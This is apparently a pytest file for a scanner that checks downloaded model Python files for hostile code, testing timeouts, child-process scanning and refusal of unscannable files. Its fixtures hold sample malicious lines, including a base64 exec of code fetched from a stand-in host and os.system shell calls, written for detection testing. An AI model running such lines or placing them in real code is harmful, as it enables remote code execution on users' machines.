# SPDX-License-Identifier: AGPL-3.0-only
# Copyright 2026-present the Unsloth AI Inc. team. All rights reserved. See /studio/LICENSE.AGPL-3.0

"""A model's Python file must not stop the server while it is scanned, and one that cannot be scanned is not clean."""

import subprocess
import time

import pytest

from utils.security import remote_code_scan as scan

_BAD = (
    "import base64, os, requests\n"
    "# caf\u00e9 \U0001f600\n"
    "os.system('id')\n"
    "exec(base64.b64decode(requests.get('http://example.test').text))\n"
)


def _findings(files):
    return scan.scan_remote_code_files(files).findings


@pytest.fixture(params = ["repository scanner", "built-in patterns"])
def _each_scanner(request, monkeypatch):
    if request.param == "built-in patterns":
        monkeypatch.setattr(scan, "_canon_cache", None)


def test_repeated_paths_are_read_once(_each_scanner):
    began = time.process_time()
    findings = _findings({"modeling_x.py": 'PATH = "' + "/tmp/" * 700 + '"\n'})
    assert scan.CRITICAL not in {f.severity for f in findings}
    assert time.process_time() - began < 2


def test_a_staged_file_is_still_found(_each_scanner):
    for text in ("/tmp/a; os.system('sh /tmp/a')", "/tmp/aPopen", "/tmp/a b\nchmod 755 +x"):
        assert [
            f for f in _findings({"m.py": f"x = '''{text}'''\n"}) if f.severity == scan.CRITICAL
        ]
    assert not _findings({"m.py": "x = '/tmp/ Popen'\n"})


def test_a_long_scan_runs_in_a_child_with_the_same_result(monkeypatch):
    here = _findings({"modeling_x.py": _BAD, "notes.txt": _BAD, "b.py": "x = 1\n"})
    assert here

    def not_here(_files):
        raise AssertionError("scanned in the server process")

    monkeypatch.setattr(scan, "_MAX_WORK_HERE", -1)
    monkeypatch.setattr(scan, "_scan_files", not_here)
    assert _findings({"modeling_x.py": _BAD, "notes.txt": _BAD, "b.py": "x = 1\n"}) == here


def test_a_file_that_cannot_be_scanned_in_time_is_refused(monkeypatch):
    monkeypatch.setattr(scan, "_MAX_WORKER_SECONDS", 1, raising = False)
    began = time.process_time()
    result = scan.scan_remote_code_files(
        {"modeling_x.py": "x = '" + "socket connect " * 500 + "'\n"}
    )
    assert time.process_time() - began < 2
    assert result.max_severity == scan.CRITICAL and not result.clean


def test_a_child_that_does_not_start_or_answer_is_refused(monkeypatch):
    monkeypatch.setattr(scan, "_MAX_WORK_HERE", -1)

    def refuse(*_args, **_kwargs):
        raise OSError("no more processes")

    monkeypatch.setattr(subprocess, "run", refuse)
    assert _findings({"m.py": "x = 1\n"})[0].severity == scan.CRITICAL
    monkeypatch.setattr(
        subprocess, "run", lambda *a, **k: subprocess.CompletedProcess(a, 0, stdout = b"")
    )
    assert _findings({"m.py": "x = 1\n"})[0].severity == scan.CRITICAL
